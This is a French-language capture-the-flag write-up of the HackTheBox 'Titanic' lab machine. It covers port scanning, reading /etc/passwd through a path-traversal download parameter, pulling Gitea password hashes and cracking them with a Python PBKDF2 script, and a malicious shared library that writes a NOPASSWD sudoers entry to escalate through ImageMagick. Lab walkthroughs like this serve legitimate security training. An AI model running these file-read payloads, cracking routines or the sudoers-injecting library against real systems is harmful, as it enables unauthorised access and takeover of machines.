---
description: >-
  Titanic HackTheBox Easy Linux machine writeup covering local file inclusion (LFI), Gitea Database Extraction, and ImageMagick Exploit [ privilege escalation ], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Titanic HackTheBox Writeup
{% embed url="http://app.hackthebox.com/machines/648" %}

{% hint style="warning" %}
**Skills:**

* **Local File Inclusion (LFI)**
* **Gitea Database Extraction**
* **ImageMagick Exploit \[ Privilege Escalation ]**
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (561).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (562).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.55 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (563).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80)

```bash
nmap -sCV -p22,80 10.10.11.55 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (564).png" alt=""><figcaption></figcaption></figure>

On ajoute ensuite l'IP à notre fichier `/etc/hosts` :

<figure><img src="../../../.gitbook/assets/image (565).png" alt="" width="563"><figcaption></figcaption></figure>

### Analyse du port 80 (HTTP)

####

<figure><img src="../../../.gitbook/assets/image (566).png" alt=""><figcaption></figcaption></figure>

### Analyse du port 80 (HTTP)

#### Détection des technologies

Avec `wappalyzer`, on identifie que le site utilise **Flask et Python**

<figure><img src="../../../.gitbook/assets/image (568).png" alt="" width="349"><figcaption></figcaption></figure>

## Local File Inclusion (LFI) <a href="#fb9e" id="fb9e"></a>

<figure><img src="../../../.gitbook/assets/image (569).png" alt="" width="423"><figcaption></figcaption></figure>

Le site propose une option pour commander un voyage, qui retourne un fichier JSON.

<figure><img src="../../../.gitbook/assets/image (570).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (571).png" alt="" width="563"><figcaption></figcaption></figure>

En interceptant la requête avec **Burp Suite**, on remarque un paramètre `download` qui permet d'accéder aux fichiers :

<figure><img src="../../../.gitbook/assets/image (572).png" alt=""><figcaption></figcaption></figure>

```bash
/download?ticket=9bff28d2-2f3a-4e5d-8879-576eb1dadf8b.json
```

On teste une inclusion de fichier :

```
/download?ticket=/etc/passwd
```

<figure><img src="../../../.gitbook/assets/image (573).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (574).png" alt=""><figcaption></figcaption></figure>

Avec `curl` :

```
curl -s --path-as-is http://titanic.htb/download?ticket=/etc/passwd
```

On récupère les utilisateurs système, dont **developer**.

<figure><img src="../../../.gitbook/assets/image (575).png" alt=""><figcaption></figcaption></figure>

### Fuzzing des sous-domaines

On recherche des sous-domaines avec **Gobuster** :

```bash
gobuster vhost -u http://titanic.htb/ --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100 -r
```

<figure><img src="../../../.gitbook/assets/image (576).png" alt=""><figcaption></figcaption></figure>

On découvre **dev.titanic.htb**, qu'on ajoute à `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/image (577).png" alt="" width="563"><figcaption></figcaption></figure>

## Exploitation de Gitea

Sur le sous-domaine **dev**, on trouve une instance **Gitea**.

<figure><img src="../../../.gitbook/assets/image (578).png" alt=""><figcaption></figcaption></figure>

#### Création d'un utilisateur

<figure><img src="../../../.gitbook/assets/image (579).png" alt=""><figcaption></figcaption></figure>

On trouve un mot de passe stocké en clair (base de donnée):

<figure><img src="../../../.gitbook/assets/image (582).png" alt=""><figcaption></figcaption></figure>

En explorant la base SQLite de Gitea, on trouve son chemin :

<figure><img src="../../../.gitbook/assets/image (583).png" alt=""><figcaption></figcaption></figure>

`/home/developer/gitea/data/gitea/gitea.db`

<figure><img src="../../../.gitbook/assets/image (584).png" alt=""><figcaption></figcaption></figure>

On s'y connecte :

```sql
sqlite3 gitea.db
.tables
```

<figure><img src="../../../.gitbook/assets/image (585).png" alt=""><figcaption></figcaption></figure>

Puis on extrait les hashs des mots de passe :

```sql
SELECT lower_name, passwd, salt FROM user;
```

<figure><img src="../../../.gitbook/assets/image (586).png" alt=""><figcaption></figcaption></figure>

### Bruteforce des Salted Hashes

#### Hash:

```
e531d398946137baea70ed6a680a54385ecff131309c0bd8f225f284406b7cbc8efc5dbef30bf1682619263444ea594cfb56|8bf3e3452b78544f8bee9400d6936d34
```

#### Salt:

```
b8dc26d526439f6f2f4523fa8ea522a2
```

On utilise un script Python pour casser le hash :

```python
import hashlib
import binascii
 
def pbkdf2_hash(password, salt, iterations=50000, dklen=50):
    hash_value = hashlib.pbkdf2_hmac(
        'sha256',
        password.encode('utf-8'),
        salt,
        iterations,
        dklen
    )
    return hash_value
 
def find_matching_password(dictionary_file, target_hash, salt, iterations=50000, dklen=50):
    target_hash_bytes = binascii.unhexlify(target_hash)
    
    with open(dictionary_file, 'r', encoding='utf-8') as file:
        count = 0
        for line in file:
            password = line.strip()
            hash_value = pbkdf2_hash(password, salt, iterations, dklen)
            count += 1
            print(f"Count: {count}: {password}")
            if hash_value == target_hash_bytes:
                print(f"\nFound password: {password}")
                return password
        print("Password not found.")
        return None
 
salt = binascii.unhexlify('8bf3e3452b78544f8bee9400d6936d34')
target_hash = 'e531d398946137baea70ed6a680a54385ecff131309c0bd8f225f284406b7cbc8efc5dbef30bf1682619263444ea594cfb56'
dictionary_file = '/usr/share/wordlists/rockyou.txt'
find_matching_password(dictionary_file, target_hash, salt)
```

#### - Le mot de passe trouvé est **25282528**.

<figure><img src="../../../.gitbook/assets/image (590).png" alt=""><figcaption></figcaption></figure>

On se connecte en SSH :

```bash
ssh developer@ticanic.htb
```

<figure><img src="../../../.gitbook/assets/image (588).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (589).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### Cron Job - Exploitation d'ImageMagick

Dans `/opt/`, on trouve un script `script.sh` exécuté automatiquement

<figure><img src="../../../.gitbook/assets/image (591).png" alt=""><figcaption></figcaption></figure>

```bash
cd /opt/app/static/assets/images
truncate -s 0 metadata.log
find /opt/app/static/assets/images/ -type f -name "*.jpg" | xargs /usr/bin/magick identify >> metadata.log
```

> Ce script shell commence par se déplacer dans le dossier `/opt/app/static/assets/images`, puis il vide le fichier `metadata.log` s'il existe. Ensuite, il recherche tous les fichiers `.jpg` dans ce répertoire et utilise la commande `identify` d'ImageMagick pour extraire leurs métadonnées (taille, format, profondeur de couleur, etc.). Ces informations sont ensuite enregistrées dans `metadata.log`. Ainsi, ce script permet de générer un fichier de métadonnées mis à jour pour toutes les images JPG présentes dans le dossier spécifié.

Le script utilise **ImageMagick**, une version vulnérable.

```bash
magicks --version
```

<figure><img src="../../../.gitbook/assets/image (592).png" alt=""><figcaption></figcaption></figure>

### Exploitation via `LD_PRELOAD`

On crée un fichier `a.c` :

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("echo 'developer ALL=(ALL) NOPASSWD:ALL' | sudo tee -a /etc/sudoers");
}
```

Compilation :

```bash
gcc -fPIC -shared -o ./libxcb.so.1 a.c -nostartfiles
```

<figure><img src="../../../.gitbook/assets/image (597).png" alt=""><figcaption></figcaption></figure>

On l'ajoute au répertoire surveillé et exécutable par `ImageMagick`. Ensuite, on exécute :

```bash
su root
```

<figure><img src="../../../.gitbook/assets/image (598).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (596).png" alt="" width="518"><figcaption></figcaption></figure>
